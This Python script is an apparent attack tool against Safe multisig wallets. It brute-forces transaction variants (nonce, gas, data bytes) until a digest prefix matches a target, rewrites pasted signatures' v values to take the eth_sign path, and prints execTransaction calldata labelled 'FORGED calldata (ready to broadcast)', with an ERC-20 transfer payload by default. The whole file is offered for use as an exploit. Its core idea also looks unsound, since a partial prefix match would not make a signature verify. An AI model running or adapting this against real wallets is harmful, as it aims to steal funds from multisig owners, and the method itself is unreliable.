#!/usr/bin/env python3
"""
safe_doublehash_collision_v4_fix1.py
====================================
• Robust domainSeparator parsing – never drops the first byte.
• Asserts final length == 32 bytes.
Everything else unchanged from the previous slick version.
"""
import argparse, sys, json, getpass, re
from typing import List, Tuple
from eth_utils import keccak, encode_hex, to_int, to_bytes
from eth_abi import encode as abi_encode
from tqdm import tqdm


# ──────────────────────────────────────────────────────────────────────────────
PREFIX_EIP712 = b"\x19\x01"
PREFIX_EIP191 = bytes.fromhex(
    "19457468657265756d205369676e6564204d6573736167653a0a3332"
)
SAFE_TX_TYPEHASH = bytes.fromhex(
    "bb8310d486368db6bd6f849402fdd73ad53d316b5a4b2644ad6efe0f941286d8"
)
EXEC_TX_SELECTOR = keccak(
    b"execTransaction(address,uint256,bytes,uint8,uint256,uint256,uint256,address,address,bytes)"
)[:4]


# ───────────────────────── helpers ────────────────────────────────────────────
def keccak256(x: bytes) -> bytes:
    return keccak(x)


def parse_hex_bytes(h: str) -> bytes:
    """Strip 0x/whitespace, pad to even length, return bytes."""
    h = re.sub(r"\s+", "", h)
    if h.startswith("0x"):
        h = h[2:]
    if len(h) % 2:
        h = "0" + h
    return bytes.fromhex(h)


def parse_domain(dom_hex: str) -> bytes:
    b = parse_hex_bytes(dom_hex)
    if len(b) > 32:
        sys.exit("domainSeparator > 32 bytes (should be exactly 32)")
    if len(b) < 32:
        b = b.rjust(32, b"\x00")  # left-pad with zeros to 32 bytes   (shouldn’t happen)
    assert len(b) == 32, "domainSeparator not 32 bytes!"
    return b


def encode_struct(tx) -> bytes:
    return abi_encode(
        [
            "bytes32",
            "address",
            "uint256",
            "bytes32",
            "uint8",
            "uint256",
            "uint256",
            "uint256",
            "address",
            "address",
            "uint256",
        ],
        [
            SAFE_TX_TYPEHASH,
            tx["to"],
            tx["value"],
            keccak256(tx["data"]),
            tx["operation"],
            tx["safeTxGas"],
            tx["baseGas"],
            tx["gasPrice"],
            tx["gasToken"],
            tx["refundReceiver"],
            tx["nonce"],
        ],
    )


def encode_tx_data(tx, domain):
    safe_tx_hash = keccak256(encode_struct(tx))
    return PREFIX_EIP712 + domain + safe_tx_hash, safe_tx_hash


def mutated_digest(tx_hash: bytes) -> bytes:
    return keccak256(PREFIX_EIP191 + tx_hash)


def parse_mutables(lst: List[str]) -> List[Tuple[str, int, int]]:
    out = []
    for spec in lst:
        if spec == "nonce":
            out.append(("nonce", 0, 4))
        else:
            f, o, l = spec.split(":")
            out.append((f, int(o), int(l)))
    return out


def apply_mut(tx, spec, ctr):
    for field, o, l in spec:
        if field == "nonce":
            tx["nonce"] = ctr
        elif field in ("safeTxGas", "baseGas"):
            mask = (1 << (8 * l)) - 1
            tx[field] = (tx[field] & ~mask) | (ctr & mask)
        elif field == "data":
            db = bytearray(tx["data"])
            db[o : o + l] = ctr.to_bytes(l, "little")
            tx["data"] = bytes(db)
        else:
            raise ValueError(f"Unsupported mutate field '{field}'")


def get_signatures(cli_val):
    if cli_val:
        sig_hex = cli_val
    else:
        sig_hex = getpass.getpass("Paste concatenated signatures (0x...): ").strip()
    if not sig_hex.startswith("0x"):
        sig_hex = "0x" + sig_hex
    sig_bytes = parse_hex_bytes(sig_hex)
    if len(sig_bytes) % 65:
        sys.exit("Signature blob length must be multiple of 65 bytes.")
    return sig_bytes


def patch_v(sig_bytes):
    patched = bytearray(sig_bytes)
    for i in range(0, len(patched), 65):
        v = patched[i + 64]
        if v in (27, 28):
            patched[i + 64] = v + 4  # 31/32
    return bytes(patched)


# ────────────────────────── main ──────────────────────────────────────────────
def main():
    pa = argparse.ArgumentParser()
    pa.add_argument("--target", required=True, help="txHash_L (0x…) 32 bytes")
    pa.add_argument("--domain", required=True, help="domainSeparator (0x…) 32 bytes")
    pa.add_argument("--prefixbits", type=int, default=48)
    pa.add_argument("--mut", action="append", default=["nonce"])
    pa.add_argument("--max-tries", type=int, default=2**32)
    pa.add_argument("--sigs", help="concatenated signatures (hex)")

    # tx template
    pa.add_argument("--to", default="0x96221423681A6d52e184d440A8efCEbB105c7242")
    pa.add_argument("--value", type=int, default=0)
    pa.add_argument(
        "--data",
        default="0xa9059cbb"
        "000000000000000000000000bdd077f651ebe7f7b3ce16fe5f2b025be2969516"
        "0000000000000000000000000000000000000000000000000000000000000000",
    )
    pa.add_argument("--operation", type=int, default=0)
    pa.add_argument("--safeTxGas", type=int, default=45746)
    pa.add_argument("--baseGas", type=int, default=0)
    pa.add_argument("--gasPrice", type=int, default=0)
    pa.add_argument("--gasToken", default="0x" + "00" * 20)
    pa.add_argument("--refundReceiver", default="0x" + "00" * 20)
    args = pa.parse_args()

    target_digest = parse_hex_bytes(args.target)
    domain = parse_domain(args.domain)
    mask = (1 << args.prefixbits) - 1
    tgt_int = to_int(target_digest) & mask

    base_tx = dict(
        to=parse_hex_bytes(args.to),
        value=args.value,
        data=parse_hex_bytes(args.data),
        operation=args.operation,
        safeTxGas=args.safeTxGas,
        baseGas=args.baseGas,
        gasPrice=args.gasPrice,
        gasToken=parse_hex_bytes(args.gasToken),
        refundReceiver=parse_hex_bytes(args.refundReceiver),
        nonce=0,
    )

    mut_spec = parse_mutables(args.mut)
    sig_bytes = get_signatures(args.sigs)
    patched_sigs = patch_v(sig_bytes)

    for ctr in tqdm(range(args.max_tries), unit=" variants"):
        tx = base_tx.copy()
        apply_mut(tx, mut_spec, ctr)

        txHashData, safeTxHash = encode_tx_data(tx, domain)
        txHash = keccak256(txHashData)
        mutDigest = mutated_digest(txHash)

        if (to_int(mutDigest) & mask) == tgt_int:
            print("\n======== COLLISION FOUND ========")
            print(f"counter        : {ctr}")
            print(f"mutatedDigest  : {encode_hex(mutDigest)}")
            print(f"targetDigest   : {encode_hex(target_digest)}")
            print("\n--- pipeline ---")
            print(f"keccak(data)   : {encode_hex(keccak256(tx['data']))}")
            print(f"safeTxHash     : {encode_hex(safeTxHash)}")
            print(f"txHashData     : {encode_hex(txHashData)}")
            print(f"txHash         : {encode_hex(txHash)}")
            print("-------------------------------\n")

            calldata = EXEC_TX_SELECTOR + abi_encode(
                [
                    "address",
                    "uint256",
                    "bytes",
                    "uint8",
                    "uint256",
                    "uint256",
                    "uint256",
                    "address",
                    "address",
                    "bytes",
                ],
                [
                    parse_hex_bytes(args.to),
                    args.value,
                    tx["data"],
                    args.operation,
                    tx["safeTxGas"],
                    tx["baseGas"],
                    args.gasPrice,
                    parse_hex_bytes(args.gasToken),
                    parse_hex_bytes(args.refundReceiver),
                    patched_sigs,
                ],
            )
            print("FORGED calldata (ready to broadcast):")
            print(encode_hex(calldata))
            break
    else:
        print("[-] No collision in given search space.")


if __name__ == "__main__":
    main()